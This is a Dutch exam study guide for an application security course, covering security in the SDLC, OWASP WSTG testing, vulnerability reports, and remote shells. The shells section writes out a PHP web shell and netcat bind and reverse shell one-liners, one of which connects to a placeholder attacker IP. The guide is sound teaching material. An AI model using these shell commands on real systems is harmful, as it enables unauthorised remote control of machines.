---
title: Application Security — SDLC, testmethode en rapportering
course: Application Security
---
# Application Security — SDLC, testmethode en rapportering

**Examen:** 70% theorie via **Canvas-quiz** op basis van de cursusdocumenten, 30% de pentest-opdracht (ShopMore). De exacte vorm staat niet op Canvas, dus leer de begrippen en voorbeelden goed.

## Overzicht: waar gaat dit bestand over?
Dit bestand beantwoordt vijf vragen. Ze volgen elkaar logisch op.

| Deel | Vraag | Kernwoord |
|---|---|---|
| 1 | **Wanneer** zorg je voor security tijdens het bouwen? | SDLC (5 fases) |
| 2 | **Hoe** test je een webapp stap voor stap? | OWASP WSTG |
| 3 | **Welke woorden** moet je uit elkaar houden? | Vulnerability, threat, exploit |
| 4 | **Wat doet een aanvaller** na een succesvolle aanval? | Web shell, bind shell, reverse shell |
| 5 | **Hoe meld je** wat je vond? | Het kwetsbaarheidsrapport |

- **Doel van de cursus:** weten welke kwetsbaarheden apps kunnen hebben (**OWASP Top 10**), hoe je ze test (labs en tools) en hoe je ze **rapporteert** aan developers en aan niet-technische mensen.
- **Waarom blijft het belangrijk?** Met AI is het makkelijker dan ooit om apps te bouwen, maar security blijft prioriteit: gestolen data, verstoorde werking en overname van systemen.

## 1. SDLC: security in elke fase van het bouwen
- **Kort gezegd:** de **SDLC** (Software Development Life Cycle) is de levenscyclus van software, van idee tot onderhoud. Security hoort in **elke fase**, niet pas op het einde.
- **Waarom?** Een fout vroeg vinden is goedkoop. Een fout vinden nadat de app live staat is duur en gevaarlijk.
- **Jargon die je overal tegenkomt:**
  - **SAST** (Static Application Security Testing): de **code lezen** zonder de app te starten.
  - **DAST** (Dynamic Application Security Testing): de **draaiende app aanvallen** zoals een pentester.
  - **SCA** (Software Composition Analysis): de **bibliotheken van anderen** controleren op bekende fouten (**CVE** = een kwetsbaarheid met een officieel nummer).
  - **Least privilege:** iedereen krijgt enkel de **minimale rechten** die nodig zijn.

| Fase | Vraag die je beantwoordt | In één zin |
|---|---|---|
| **1. Before development** | Zijn we klaar om veilig te starten? | Mensen, regels en tools voorbereiden |
| **2. Definition & Design** | Hoe zou iemand dit kunnen aanvallen? | Aanvallen bedenken vóór je bouwt |
| **3. Development** | Schrijven we veilige code? | Veilig programmeren en meteen testen |
| **4. Deployment** | Is het veilig live te zetten? | Veilig uitrollen en de draaiende app testen |
| **5. Maintenance** | Blijft het veilig na de lancering? | Opvolgen, updaten en reageren |

### Fase 1: Before development (voorbereiden)
- **Doel:** een goede basis leggen voor je een regel code schrijft.
- **Security awareness en training:** ontwikkelaars leren welke fouten bestaan en hoe ze ze vermijden.
- **Security policies en standards:** afspraken die iedereen volgt. Voorbeeld: de **OWASP Secure Coding Practices**, een lijst met regels om veilig te programmeren.
- **Tools kiezen:** je beslist welke tools je gaat gebruiken: SAST, DAST en dependency scanners (tools die gebruikte bibliotheken controleren).
- **Threat intelligence:** informatie verzamelen over wie aanvalt en met welke technieken.

### Fase 2: Definition & Design (ontwerpen: security by design)
- **Doel:** security zit in het **ontwerp**, niet als pleister achteraf. Dat heet **security by design**.
- **Threat modeling:** bedenken hoe iemand je systeem kan aanvallen, nog voor je het bouwt. Handige hulpmiddelen:
  - **STRIDE** = 6 soorten bedreigingen: **S**poofing (zich voordoen als iemand anders), **T**ampering (data wijzigen), **R**epudiation (achteraf ontkennen dat je iets deed), **I**nformation disclosure (data lekt), **D**enial of service (de dienst platleggen) en **E**levation of privilege (meer rechten krijgen).
  - **DFD** (data flow diagram): een tekening van hoe data door het systeem stroomt.
- **Security requirements:** de beveiligingseisen vooraf opschrijven. Voorbeelden: **TLS 1.3** (versleutelde verbinding), **MFA** (meerdere inlogstappen) en **RBAC** (role-based access control: rechten per rol).
- **Architectural risk analysis:** de dataflows en de **trust boundaries** bekijken. Een trust boundary is de grens waar data van een onbetrouwbare naar een betrouwbare zone gaat (bv. van het internet naar je server). Daar moet je altijd controleren.
- **Privacy by design:** privacy meteen inbouwen. **Dataminimalisatie** (enkel verzamelen wat nodig is), **pseudonimisering** (namen vervangen door codes), een **DPIA** (onderzoek naar privacyrisico's) en de **GDPR** (Europese privacywet).

### Fase 3: Development (veilig coderen en testen)
- **Doel:** de code zelf veilig schrijven en meteen controleren.
- **Secure coding:** input valideren, geen **hardcoded secrets** (wachtwoorden of sleutels in de code) en **prepared statements** tegen SQLi.
- **SAST:** de broncode automatisch laten scannen op fouten.
- **SCA:** de open-source bibliotheken controleren op bekende kwetsbaarheden (CVE's).
- **Peer code reviews:** een collega leest je code na.
- **Secrets management:** wachtwoorden en sleutels bewaren in een **vault** (een beveiligde kluis) in plaats van in code.

### Fase 4: Deployment (veilig uitrollen)
- **Doel:** de app veilig live zetten en testen terwijl ze draait.
- **IaC-scanning:** **IaC** (Infrastructure as Code) betekent dat je servers via code opzet. Die code scan je op fouten.
- **Configuration hardening:** de configuratie dichtmaken. Geen standaardwachtwoorden (default credentials), veilige headers en TLS aan.
- **DAST:** de draaiende app testen, een pentest.
- **CI/CD-pipeline security:** de **pipeline** (het automatische bouw- en uitrolproces) beveiligen. **Signed artifacts** zijn digitaal ondertekende builds, zodat niemand ze ongemerkt kan aanpassen. Daarnaast least privilege.
- **Zero trust:** niemand automatisch vertrouwen, ook niet binnen het eigen netwerk. Alles wordt gecontroleerd.

### Fase 5: Maintenance (onderhouden en opvolgen)
- **Doel:** de app veilig houden na de lancering.
- **Patch management en vulnerability scanning:** updates installeren en regelmatig scannen op nieuwe kwetsbaarheden.
- **WAF en RASP:** een **WAF** (Web Application Firewall) filtert kwaadaardig webverkeer vóór de app. **RASP** (Runtime Application Self-Protection) is bescherming die in de app zelf zit en aanvallen tegenhoudt terwijl ze draait.
- **Monitoring en logging:** bijhouden wat er gebeurt. Een **SIEM** verzamelt logs van alle systemen en geeft alarm bij verdacht gedrag.
- **Incident response:** een plan voor het moment dat het misgaat.
- **Bug bounty en responsible disclosure:** een **bug bounty** beloont wie een fout meldt. Bij **responsible disclosure** meld je de fout eerst aan het bedrijf voor je ze publiek maakt.
- **Threat hunting:** actief zoeken naar aanvallers die al binnen zijn.

### SAST, DAST en SCA vergeleken
| | **SAST** | **DAST** | **SCA** |
|---|---|---|---|
| Wat test het? | Je **eigen code** | De **draaiende app** | De **bibliotheken van anderen** |
| Wanneer? | Tijdens het schrijven (fase 3) | Na het uitrollen (fase 4) | Tijdens het schrijven (fase 3) |
| Voorbeeld | Vindt een SQL-query die uit invoer is opgebouwd | Probeert echt een SQLi in de live app | Meldt dat een gebruikte library een bekende CVE heeft |

**Test jezelf**
- **In welke fase doe je threat modeling?** Fase 2, Definition & Design.
- **Wat is het verschil tussen SAST en DAST?** SAST leest de code, DAST valt de draaiende app aan.
- **Wat doet een WAF?** Filtert kwaadaardig webverkeer voor het de app bereikt.
- **Waarom een vault?** Om geen wachtwoorden of sleutels in de code te hebben.

## 2. Pentest-methodologie: OWASP WSTG
- **Kort gezegd:** niet "op goed geluk" of "als kippen zonder kop" testen, maar een **beproefde lijst** afwerken: de **OWASP Web Security Testing Guide** (WSTG). Zo vergeet je niets.
- **Twee manieren van testen, in deze volgorde:**
  1. **Passive testing (information gathering):** je gebruikt de app als gewone gebruiker, kijkt naar HTTP-requests en -responses en zoekt welke webserver, database en versies gebruikt worden.
  2. **Active testing:** je probeert echt aanvallen uit, volgens 11 categorieën.

| # | Categorie | Vraag die je stelt |
|---|---|---|
| 1 | **Configuration and Deployment Management** | Hoe is de server ingesteld? |
| 2 | **Identity Management** | Hoe werken registratie, wachtwoord resetten en rollen? |
| 3 | **Authentication** | Is het inloggen en "blijf ingelogd" veilig? |
| 4 | **Authorization** | Mag iedereen enkel wat hij mag? (privilege escalation) |
| 5 | **Session Management** | Zijn cookies en sessievariabelen goed beveiligd? |
| 6 | **Input Validation** | Wordt invoer gecontroleerd? (SQLi, XSS) |
| 7 | **Error Handling** | Lekken foutcodes of stack traces info? |
| 8 | **Weak Cryptography** | Zijn wachtwoorden en verkeer goed versleuteld? |
| 9 | **Business Logic** | Zijn er logische fouten in de werking? (bv. een negatieve hoeveelheid bestellen) |
| 10 | **Client-side** | Zijn er fouten in de browser? (DOM-based XSS, browser storage) |
| 11 | **API Testing** | Zijn de API's veilig? |

**Test jezelf**
- **Wat is het verschil tussen passive en active testing?** Passive: kijken en info verzamelen. Active: aanvallen echt uitproberen.
- **Bij welke categorie hoort SQLi?** Input Validation.

## 3. Drie woorden uit elkaar houden
- **Kort gezegd:** denk aan een kasteel.

| Begrip | Betekenis | Kasteel-analogie |
|---|---|---|
| **Vulnerability** | de zwakke plek | de lage muur |
| **Threat** | het potentiële gevaar of de dader | het vijandige leger |
| **Exploit** | de techniek die de zwakke plek uitbuit | de ladder om over de muur te klimmen |

## 4. Toegang op afstand: shells
- **Kort gezegd:** als een aanvaller een kwetsbaarheid vindt, wil hij daarna vaak **commando's uitvoeren op de machine**. Daarvoor gebruikt hij een **shell** (een opdrachtvenster op afstand).

| Soort | Wie luistert? | Wie verbindt? |
|---|---|---|
| **Web shell** | De webserver zelf | Je gebruikt het via de browser |
| **Bind shell** | Het **doelwit** opent een poort | De **aanvaller** verbindt ernaartoe |
| **Reverse shell** | De **aanvaller** luistert | Het **doelwit** verbindt naar buiten |

- **Web shell:** een script dat op de webserver geüpload of geïnjecteerd wordt. Voorbeeld PHP: `<?php system($_GET['cmd']);?>`.
- **Bind shell, voorbeeld:** `nc -lvp 1337 -e /bin/bash` op het doelwit (`l` = listen, `v` = verbose, `p` = poort, `e` = commando uitvoeren na verbinding). De aanvaller verbindt met `nc <ip> 1337`.
- **Reverse shell, voorbeeld:** de aanvaller luistert met `nc -lvp 1337`. Het doelwit doet `nc <aanvaller-ip> 1337 -e /bin/bash`.
- **Waarom bijna altijd reverse?** Firewalls blokkeren meestal **inkomende** verbindingen en NAT verhindert een directe route. **Uitgaande** verbindingen zijn vaak wel toegelaten (updates, externe API's). Een bind shell op poort 80 of 443 valt ook snel op, want dan werkt de webserver niet meer.

**Test jezelf**
- **Wat is het verschil tussen een bind en een reverse shell?** Bind: het doelwit luistert. Reverse: de aanvaller luistert en het doelwit verbindt naar buiten.

## 5. Het kwetsbaarheidsrapport
- **Waarom rapporteren?** Samen verdedigen (iedereen is op de hoogte), misbruik voorkomen, regelgeving naleven (datalekken voorkomen, GDPR) en de security verbeteren (trends zien, betere controles).
- **Waarom ook analyseren?** Niet elke kwetsbaarheid is even erg. Door ze te beoordelen en te prioriteren weet je welke meteen aandacht nodig hebben.

### Opbouw van een rapport, van boven naar onder
| # | Onderdeel | Voor wie / wat staat erin? |
|---|---|---|
| 1 | **Executive Summary** | Voor niet-technische lezers en beslissers: de kern in gewone taal |
| 2 | **List of Findings** | Alle bevindingen op een rij, gesorteerd op ernst |
| 3 | **Recommendations** | Aanbevelingen op hoog niveau |
| 4 | **Scoping** | Welke assets zijn getest (IP-adressen, URL's, applicatienamen) |
| 5 | **Methodology** | Hoe je getest hebt (scans, handmatig, tools, verwijzingen naar OWASP Top 10 en WSTG) |
| 6 | **Findings** | Het hoofdgedeelte: elke bevinding apart uitgewerkt |

### Zo ziet één bevinding eruit
- **Severity / Risk rating:** de ernst (Low, Medium, High, Critical).
- **Description:** wat is het probleem?
- **Proof of Concept / Steps for Reproduction:** het **bewijs** en de stappen om het na te doen, met screenshots of volledige HTTP-requests en -responses.
- **Impact / Risk:** wat kan er misgaan? Verwijs naar vertrouwelijkheid, integriteit en beschikbaarheid.
- **Recommendation / Mitigation:** hoe los je het op? Geef links voor developers.
- **Tip:** rapporteer **wat je bewezen hebt**, niet wat je veronderstelt. Schrijf de aanbeveling voor het team dat ze moet uitvoeren.

### Tools om rapporten te maken
- **Dradis:** centraliseert resultaten en exporteert naar Word, Excel, HTML, CSV en XML. Gratis Community Edition, één project tegelijk.
- **Faraday:** meer dan 150 integraties, ontdubbelt automatisch en zit in Kali Linux.
- **PwnDoc:** gratis en open source, maakt Docx-rapporten, meertalig en voor meerdere gebruikers.

**Test jezelf**
- **Wat komt als eerste in een rapport en voor wie?** De executive summary, voor niet-technische lezers.
- **Wat is een proof of concept?** Het bewijs, met de stappen om de kwetsbaarheid te reproduceren.
